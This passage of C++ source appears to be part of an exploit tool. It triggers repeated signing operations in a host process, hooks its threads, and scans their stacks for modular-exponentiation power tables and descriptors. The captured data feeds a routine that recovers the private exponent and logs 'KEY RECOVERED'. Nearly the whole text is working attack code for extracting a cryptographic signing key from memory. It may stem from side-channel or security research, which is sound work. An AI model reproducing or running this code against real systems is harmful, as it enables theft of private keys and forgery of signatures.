        for (const auto& t : ts) {
            if (!t.ok || t.stack.size < 4096) continue;
            bool dup = false;
            for (auto& c : out) if (c.hi == t.stack.hi) { dup = true; break; }
            if (!dup) out.push_back({t.stack.lo, t.stack.hi, t.stack.size});
        }
        return out;
    };

    std::atomic<bool> stop{false};
    std::atomic<bool> trig_paused{false};
    std::atomic<bool> trig_go{false};
    std::atomic<bool> trig_busy{false};
    std::thread trig([&]() {
        while (!trig_go.load(std::memory_order_relaxed)) {
            std::this_thread::sleep_for(std::chrono::milliseconds(1));
        }
        while (!stop.load(std::memory_order_relaxed)) {
            if (trig_paused.load(std::memory_order_relaxed)) {
                std::this_thread::sleep_for(std::chrono::milliseconds(2));
                continue;
            }
            trig_busy.store(true, std::memory_order_relaxed);
            if (trigger) trigger();
            trig_busy.store(false, std::memory_order_relaxed);
            int tms = 200;
            if (const char* tm = std::getenv("BBL_TRIGGER_MS")) { int v = std::atoi(tm); if (v >= 1) tms = v; }
            std::this_thread::sleep_for(std::chrono::milliseconds(tms));
        }
    });
    std::this_thread::sleep_for(std::chrono::milliseconds(80));

    // Trigger thread now exists, so its stack is included. Cache stack ranges
    // before arming the worker hook; the caller stack holding the signing power
    // table belongs to one of these existing host threads.
    auto stacks = list_stacks();
    std::fprintf(stderr, "[exp-capture] stack candidates=%zu\n", stacks.size());

    const size_t MAX_TOP = 0x5000;
    auto find_table_in = [&](const std::vector<uint8_t>& buf, int64_t* rel_out, BN_CTX* c) -> bool {
        size_t n = buf.size();
        for (size_t off = 0; off + 256 <= n; off += 4) {
            if (!is_one_256(buf.data() + off)) continue;
            for (int k = 0; k < 16; ++k) {
                if ((size_t)k * 256 > off) break;
                size_t st = off - (size_t)k * 256;
                if (!validate_table_at(buf.data(), st, n, N, c)) continue;
                *rel_out = (int64_t)st - (int64_t)n;
                return true;
            }
        }
        return false;
    };

    install_thread_hook_mem(10);

    uint64_t caller_hi = 0;
    std::vector<std::vector<uint8_t>> tables, descs;
    std::atomic<size_t> table_count{0}, desc_count{0};
    std::string prev_tbl, prev_desc;
    std::thread poller([&]() {
        int poll_us = 250;
        if (const char* pu = std::getenv("BBL_PROD_POLL_US")) { int v = std::atoi(pu); if (v >= 50) poll_us = v; }
        while (!stop.load(std::memory_order_relaxed)) {
            std::vector<uint8_t> buf;
            bool got = false;
            int64_t rel = 0;
            BN_CTX* pctx = BN_CTX_new();
            if (caller_hi == 0) {
                for (const auto& st : stacks) {
                    std::vector<uint8_t> sbuf;
                    if (!read_stack_top(st.hi, MAX_TOP, sbuf)) continue;
                    int64_t r = 0;
                    if (pctx && find_table_in(sbuf, &r, pctx)) {
                        caller_hi = st.hi; rel = r; buf.swap(sbuf); got = true;
                        std::fprintf(stderr, "[exp-capture] caller stack hi=0x%llx size=%zu tbl_rel=%lld\n",
                                     (unsigned long long)caller_hi, buf.size(), (long long)rel);
                        break;
                    }
                }
            } else if (read_stack_top(caller_hi, MAX_TOP, buf)) {
                int64_t r = 0;
                if (pctx && find_table_in(buf, &r, pctx)) { rel = r; got = true; }
            }
            if (pctx) BN_CTX_free(pctx);
            if (got) {
                int64_t st64 = (int64_t)buf.size() + rel;
                int64_t db64 = st64 + 0x1000;
                if (st64 >= 0 && st64 + 4096 <= (int64_t)buf.size() &&
                    db64 >= 0 && db64 + 10 * 0x120 <= (int64_t)buf.size()) {
                    size_t st = (size_t)st64, db = (size_t)db64;
                    std::string tbl(reinterpret_cast<const char*>(buf.data() + st), 4096);
                    if (tbl != prev_tbl) {
                        tables.emplace_back(buf.begin() + st, buf.begin() + st + 4096);
                        table_count.store(tables.size(), std::memory_order_relaxed);
                        prev_tbl.swap(tbl);
                    }
                    std::string desc(reinterpret_cast<const char*>(buf.data() + db), 10 * 0x120);
                    if (desc != prev_desc) {
                        descs.emplace_back(buf.begin() + db, buf.begin() + db + 10 * 0x120);
                        desc_count.store(descs.size(), std::memory_order_relaxed);
                        prev_desc.swap(desc);
                    }
                }
            }
            sleep_us_precise(caller_hi == 0 ? 2000 : poll_us);
        }
    });

    trig_go.store(true, std::memory_order_relaxed);
    trig_paused.store(false, std::memory_order_relaxed);
    std::fprintf(stderr, "[exp-capture] fresh trigger started; waiting for held workers\n");
    const int timeout_ms = (seconds > 0) ? seconds * 1000 : 300000;
    auto t0 = std::chrono::steady_clock::now();
    bool started_all = false;
    bool stalled = false;
    long last_progress = -1;
    long done_prev = 0;
    long first_done_ms = -1;
    long last_done_ms = -1;
    long last_elapsed_ms = -1;
    while (std::chrono::duration_cast<std::chrono::milliseconds>(
               std::chrono::steady_clock::now() - t0).count() < timeout_ms) {
        long elapsed = (long)std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - t0).count();
        last_elapsed_ms = elapsed;
        int started = g_steppers_started.load();
        int active = g_steppers_active.load();
        if (elapsed / 2000 != last_progress) {
            last_progress = elapsed / 2000;
            std::fprintf(stderr, "[exp-capture] wait %ldms started=%d active=%d hook_recs=%zu tables=%zu descs=%zu flip_hits=%lld slices=%lld getfail=%lld setok=%lld setfail=%lld\n",
                         elapsed, started, active,
                         g_hookmem_count.load(std::memory_order_relaxed),
                         table_count.load(std::memory_order_relaxed),
                         desc_count.load(std::memory_order_relaxed),
                         bbl::verdict_flip_hits(),
                         g_step_slices.load(std::memory_order_relaxed),
                         g_step_getfail.load(std::memory_order_relaxed),
                         g_step_setok.load(std::memory_order_relaxed),
                         g_step_setfail.load(std::memory_order_relaxed));
        }
        if (started >= 10 && active == 0) {
            started_all = true;
            trig_paused.store(true, std::memory_order_relaxed);
            break;
        }
        long done = (long)started - (long)active;
        if (done > done_prev) {
            done_prev = done;
            last_done_ms = elapsed;
            if (first_done_ms < 0) first_done_ms = elapsed;
        }
        // Adaptive stall deadline: once a stepper has finished, the remaining
        // chains complete within a bounded multiple of the first one's
        // runtime. If some steppers are still running but no further stepper
        // finishes for that long, one is stuck; stop waiting and let the
        // caller's retry take over instead of burning the full timeout.
        // BBL_STALL_MS overrides the computed budget (for calibration runs).
        if (first_done_ms >= 0 && active > 0) {
            long budget_ms = std::max(12000L, first_done_ms * 4);
            if (const char* sm = std::getenv("BBL_STALL_MS")) {
                int v = std::atoi(sm);
                if (v > 0) budget_ms = v;
            }
            if (elapsed - last_done_ms > budget_ms) {
                stalled = true;
                break;
            }
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(5));
    }
    if (stalled) {
        std::fprintf(stderr, "[exp-capture] stall: no stepper finished for %ldms "
                             "(first done at %ldms, started=%d active=%d); abandoning wait early\n",
                     last_done_ms >= 0 ? last_elapsed_ms - last_done_ms : 0L, first_done_ms,
                     g_steppers_started.load(), g_steppers_active.load());
        std::fflush(stderr);
    }
    std::fprintf(stderr, "[exp-capture] wait done started_all=%d started=%d active=%d\n",
                 (int)started_all, g_steppers_started.load(), g_steppers_active.load());
    std::fflush(stderr);
    if (!started_all && g_steppers_started.load() >= 10 && g_steppers_active.load() == 0)
        started_all = true;   // all steppers completed just as the wait ended
    if (!started_all) {
        // Incomplete capture: skip the teardown and recovery path, which waits
        // on threads that may never reach a quiescent state, and end the
        // process directly. A retry runs in a fresh process.
        std::fflush(stderr);
        TerminateProcess(GetCurrentProcess(), 1u);
    }
    if (started_all) {
        std::this_thread::sleep_for(std::chrono::milliseconds(700));
    } else {
        trig_paused.store(true, std::memory_order_relaxed);
        g_stepper_abort.store(true);
        auto wt = std::chrono::steady_clock::now();
        while (g_steppers_active.load() > 0 &&
               std::chrono::duration_cast<std::chrono::milliseconds>(
                   std::chrono::steady_clock::now() - wt).count() < 3000) {
            std::this_thread::sleep_for(std::chrono::milliseconds(10));
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(200));
        std::fprintf(stderr, "[exp-capture] abort sent, active=%d\n", g_steppers_active.load());
        std::fflush(stderr);
    }
    std::fprintf(stderr, "[exp-capture] stopping poller and hook\n");
    std::fflush(stderr);
    stop.store(true, std::memory_order_relaxed);
    if (poller.joinable()) poller.join();
    std::fprintf(stderr, "[exp-capture] poller joined\n");
    std::fflush(stderr);
    stop_thread_hook_mem();
    bbl::flip_stop_background_rearm();
    std::fprintf(stderr, "[exp-capture] rearm stopped\n");
    std::fflush(stderr);
    // The trigger thread can still be inside a blocking send_message call; it
    // is detached and will end when the process exits.
    if (trig.joinable()) trig.detach();
    std::fprintf(stderr, "[exp-capture] capture finished: threads_started=%d tables=%zu descs=%zu hook_recs=%zu\n",
                 g_steppers_started.load(), tables.size(), descs.size(), g_hookmem.size());
    std::fflush(stderr);

    std::fprintf(stderr, "[exp-capture] starting recovery...\n");
    std::fflush(stderr);
    bool ok = recover_exp_key_from_memory(N, bnctx, tables, descs, out_path, &res.chains, res.detail);
    res.ok = ok;
    emit_kstats();
    std::fprintf(stderr, "[exp-capture] recovery returned ok=%d chains=%d detail=%s\n",
                 (int)ok, res.chains, res.detail.c_str());
    if (ok) std::fprintf(stderr, "[exp-capture] *** KEY RECOVERED: %d chains, %s -> %s ***\n",
                         res.chains, res.detail.c_str(), out_path.c_str());
    else std::fprintf(stderr, "[exp-capture] recovery failed: %s\n", res.detail.c_str());
    BN_CTX_free(bnctx);
    BN_free(N);
    return res;
}

} // namespace bbl
